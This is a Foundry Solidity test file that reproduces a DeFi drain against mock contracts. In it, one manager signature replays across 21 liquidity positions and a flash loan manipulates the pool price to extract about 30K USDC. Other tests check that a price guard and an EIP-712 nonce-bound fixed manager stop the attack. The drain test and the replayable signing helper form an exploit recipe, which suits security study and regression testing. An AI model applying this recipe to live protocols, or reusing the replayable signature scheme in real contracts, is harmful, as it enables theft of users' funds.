// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import { Test } from "forge-std/Test.sol";

import { MockERC20 } from "../src/mocks/MockERC20.sol";
import { MockUniswapV3Pool } from "../src/mocks/MockUniswapV3Pool.sol";
import { MockPositionManager } from "../src/mocks/MockPositionManager.sol";
import { MockAavePool } from "../src/mocks/MockAavePool.sol";
import { MockExitRouter } from "../src/mocks/MockExitRouter.sol";
import { AtomicGreenManager } from "../src/AtomicGreenManager.sol";
import { AtomicGreenManagerPriceGuarded } from "../src/AtomicGreenManagerPriceGuarded.sol";
import { AtomicGreenManagerFixed } from "../src/AtomicGreenManagerFixed.sol";
import { AtomicGreenAttack } from "../src/AtomicGreenAttack.sol";
import { IAtomicGreenManager } from "../src/interfaces/IAtomicGreenManager.sol";

contract AtomicGreenTest is Test {
    MockERC20 internal arb;
    MockERC20 internal usdc;
    MockAavePool internal aave;
    MockExitRouter internal exitRouter;

    uint256 internal constant MANAGER_PK = 0xA11CE;
    address internal managerSigner;
    address internal constant ATTACKER = address(0xB0B);
    address internal constant FEE_SINK = address(0xFEE);

    uint256 internal constant INITIAL_ARB_RESERVE = 3_000_000e18;
    uint256 internal constant INITIAL_USDC_RESERVE = 300_000e6;
    uint256 internal constant POSITION_ARB = 125_000e18;
    uint256 internal constant POSITION_USDC = 12_500e6;
    uint256 internal constant LOWER_PRICE = 70_000_000_000_000_000; // 0.07
    uint256 internal constant UPPER_PRICE = 150_000_000_000_000_000; // 0.15

    // At the initial 0.10 price the position is 62.5% ARB / 37.5% USDC.
    uint256 internal constant GENUINE_ARB_OUT = 78_125e18;
    uint256 internal constant GENUINE_USDC_OUT = 4_687_500_000; // 4,687.5 USDC

    uint256 internal constant FLASH_AMOUNT = 2_230_717_800_000_000_000_000_000;
    uint256 internal constant EXIT_PRICE = 76_250_000_000_000_000; // 0.07625

    function setUp() public {
        vm.warp(1_800_000_000);
        managerSigner = vm.addr(MANAGER_PK);

        arb = new MockERC20("Arbitrum", "ARB", 18);
        usdc = new MockERC20("USD Coin", "USDC", 6);
        aave = new MockAavePool();
        exitRouter = new MockExitRouter(arb, usdc, EXIT_PRICE);

        arb.mint(address(aave), 3_000_000e18);
        usdc.mint(address(exitRouter), 1_000_000e6);
    }

    // ---------------------------------------------------------------------
    // Fixtures
    // ---------------------------------------------------------------------

    function _deployPool() internal returns (MockUniswapV3Pool pool, MockPositionManager pm) {
        pool = new MockUniswapV3Pool(arb, usdc, INITIAL_ARB_RESERVE, INITIAL_USDC_RESERVE);
        arb.mint(address(pool), INITIAL_ARB_RESERVE);
        usdc.mint(address(pool), INITIAL_USDC_RESERVE);

        pm = new MockPositionManager(pool);
        pool.setPositionManager(address(pm));
    }

    function _mintPositions(MockPositionManager pm, address owner) internal returns (uint256[] memory ids) {
        ids = new uint256[](21);
        for (uint256 i = 0; i < 21; i++) {
            ids[i] = pm.mint(owner, POSITION_ARB, POSITION_USDC, LOWER_PRICE, UPPER_PRICE);
        }
    }

    // ---------------------------------------------------------------------
    // Signing helpers
    // ---------------------------------------------------------------------

    function _signVulnerable(uint256 amount) internal returns (bytes memory) {
        bytes32 digest = keccak256(abi.encode(amount));
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(MANAGER_PK, digest);
        return abi.encodePacked(r, s, v);
    }

    function _signFixed(
        AtomicGreenManagerFixed manager,
        uint256 positionId,
        address caller,
        address recipient,
        uint256 amount,
        uint256 nonce,
        uint256 deadline
    ) internal returns (bytes memory) {
        bytes32 digest = manager.hashBurn(positionId, caller, recipient, amount, nonce, deadline);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(MANAGER_PK, digest);
        return abi.encodePacked(r, s, v);
    }

    // ---------------------------------------------------------------------
    // Tests
    // ---------------------------------------------------------------------

    /// @notice A genuine manager signature authorises one burn at the honest price.
    function testGenuineBurnIsAccepted() public {
        (, MockPositionManager pm) = _deployPool();
        AtomicGreenManager manager = new AtomicGreenManager(managerSigner, pm);
        uint256[] memory ids = _mintPositions(pm, address(manager));

        bytes memory signature = _signVulnerable(GENUINE_ARB_OUT);

        vm.prank(ATTACKER);
        manager.partialBurn(ids[0], GENUINE_ARB_OUT, ATTACKER, signature);

        assertEq(arb.balanceOf(ATTACKER), GENUINE_ARB_OUT);
        assertEq(usdc.balanceOf(ATTACKER), GENUINE_USDC_OUT);
        (,,,,, bool burned) = pm.positions(ids[0]);
        assertTrue(burned);
    }

    /// @notice One signature is accepted for all 21 positions. The digest does not
    ///         include the position id, caller, recipient, nonce, deadline, or
    ///         chain id, so every position sees the same valid authorization.
    function testOneManagerSignatureReplaysAcrossTwentyOnePositions() public {
        (, MockPositionManager pm) = _deployPool();
        AtomicGreenManager manager = new AtomicGreenManager(managerSigner, pm);
        uint256[] memory ids = _mintPositions(pm, address(manager));

        bytes memory signature = _signVulnerable(GENUINE_ARB_OUT);

        for (uint256 i = 0; i < ids.length; i++) {
            vm.prank(ATTACKER);
            manager.partialBurn(ids[i], GENUINE_ARB_OUT, ATTACKER, signature);

            (,,,,, bool burned) = pm.positions(ids[i]);
            assertTrue(burned);
        }

        assertGt(arb.balanceOf(ATTACKER), 0);
        assertGt(usdc.balanceOf(ATTACKER), 0);
        emit log_named_uint("ARB received by replay", arb.balanceOf(ATTACKER));
        emit log_named_uint("USDC received by replay", usdc.balanceOf(ATTACKER));
    }

    /// @notice EIP-712 binding plus a consumed nonce stops both cross-position
    ///         replay and reuse of the same position authorization.
    function testFixedManagerRejectsReplayAndNonceReuse() public {
        (MockUniswapV3Pool pool, MockPositionManager pm) = _deployPool();
        AtomicGreenManagerFixed manager = new AtomicGreenManagerFixed(managerSigner, pm, pool, 500);
        uint256[] memory ids = _mintPositions(pm, address(manager));

        uint256 deadline = block.timestamp + 1 hours;
        bytes memory signature = _signFixed(manager, ids[0], ATTACKER, ATTACKER, GENUINE_ARB_OUT, 0, deadline);

        // The genuine authorization succeeds.
        vm.prank(ATTACKER);
        manager.partialBurn(ids[0], GENUINE_ARB_OUT, ATTACKER, deadline, signature);

        // The same signature on a different position is rejected.
        vm.prank(ATTACKER);
        vm.expectRevert("BadSignature");
        manager.partialBurn(ids[1], GENUINE_ARB_OUT, ATTACKER, deadline, signature);

        // Reusing the same position is rejected because nonce 0 is spent.
        vm.prank(ATTACKER);
        vm.expectRevert("BadSignature");
        manager.partialBurn(ids[0], GENUINE_ARB_OUT, ATTACKER, deadline, signature);
    }

    /// @notice The vulnerable manager plus a flash loan plus one replayed
    ///         signature drains the 21 positions and repays the loan atomically.
    function testFlashLoanManipulationDrainsVulnerableManager() public {
        (MockUniswapV3Pool pool, MockPositionManager pm) = _deployPool();
        AtomicGreenManager manager = new AtomicGreenManager(managerSigner, pm);
        uint256[] memory ids = _mintPositions(pm, address(manager));

        bytes memory signature = _signVulnerable(GENUINE_ARB_OUT);

        vm.prank(ATTACKER);
        AtomicGreenAttack attack = new AtomicGreenAttack(
            IAtomicGreenManager(address(manager)),
            pool,
            aave,
            arb,
            usdc,
            exitRouter,
            FEE_SINK,
            ids,
            GENUINE_ARB_OUT,
            signature
        );

        uint256 attackerUsdcBefore = usdc.balanceOf(ATTACKER);
        uint256 poolArbBefore = arb.balanceOf(address(pool));

        vm.prank(ATTACKER);
        attack.run(FLASH_AMOUNT, 25_000e6);

        uint256 profit = usdc.balanceOf(ATTACKER) - attackerUsdcBefore;
        emit log_named_uint("attacker USDC profit", profit);
        emit log_named_uint("pool ARB removed", poolArbBefore - arb.balanceOf(address(pool)));

        assertGe(profit, 29_000e6, "attacker did not reproduce the ~$30K drain");
        assertEq(
            poolArbBefore - arb.balanceOf(address(pool)), 394_282_200_000_000_000_000_000, "unexpected net ARB loss"
        );
        assertLt(pool.spotPrice(), LOWER_PRICE, "pool should still be below the position range");
        assertGt(usdc.balanceOf(FEE_SINK), 0, "USDC.e leg was not routed to the fee sink");
    }

    /// @notice The price guard alone stops the attack even though the signature is
    ///         still replayable. The flash loan reverts, so no funds move.
    function testPriceGuardAloneBlocksFlashLoanManipulation() public {
        (MockUniswapV3Pool pool, MockPositionManager pm) = _deployPool();
        AtomicGreenManagerPriceGuarded manager = new AtomicGreenManagerPriceGuarded(managerSigner, pm, pool, 500);
        uint256[] memory ids = _mintPositions(pm, address(manager));

        bytes memory signature = _signVulnerable(GENUINE_ARB_OUT);

        vm.prank(ATTACKER);
        AtomicGreenAttack attack = new AtomicGreenAttack(
            IAtomicGreenManager(address(manager)),
            pool,
            aave,
            arb,
            usdc,
            exitRouter,
            FEE_SINK,
            ids,
            GENUINE_ARB_OUT,
            signature
        );

        vm.prank(ATTACKER);
        vm.expectRevert("PriceDeviation");
        attack.run(FLASH_AMOUNT, 25_000e6);

        assertEq(usdc.balanceOf(ATTACKER), 0, "attacker should not profit");
        assertEq(arb.balanceOf(address(pool)), INITIAL_ARB_RESERVE, "pool state should be restored");
    }

    /// @notice Even a valid signature for the genuine position is rejected once
    ///         the spot has been moved. The price guard fires first; if the TWAP
    ///         catches up, the amount check still rejects the burn.
    function testFixedManagerRejectsManipulatedGenuineBurn() public {
        (MockUniswapV3Pool pool, MockPositionManager pm) = _deployPool();
        AtomicGreenManagerFixed manager = new AtomicGreenManagerFixed(managerSigner, pm, pool, 500);
        uint256[] memory ids = _mintPositions(pm, address(manager));

        uint256 deadline = block.timestamp + 1 hours;
        bytes memory signature = _signFixed(manager, ids[0], ATTACKER, ATTACKER, GENUINE_ARB_OUT, 0, deadline);

        // Give the attacker enough ARB to reproduce the flash-loan swap directly.
        arb.mint(ATTACKER, FLASH_AMOUNT);
        vm.startPrank(ATTACKER);
        arb.approve(address(pool), FLASH_AMOUNT);
        pool.swapArbForUsdc(FLASH_AMOUNT, 0, ATTACKER);
        vm.stopPrank();

        // The signature is valid, but the spot is far from the TWAP.
        vm.prank(ATTACKER);
        vm.expectRevert("PriceDeviation");
        manager.partialBurn(ids[0], GENUINE_ARB_OUT, ATTACKER, deadline, signature);

        // Let the TWAP catch up to the manipulated price. The amount check still
        // rejects the burn: the signed 78,125 ARB no longer matches the 125,000
        // ARB composition at the crashed price.
        vm.warp(block.timestamp + 11 minutes);
        pool.updateTwap();

        vm.prank(ATTACKER);
        vm.expectRevert("AmountMismatch");
        manager.partialBurn(ids[0], GENUINE_ARB_OUT, ATTACKER, deadline, signature);
    }
}
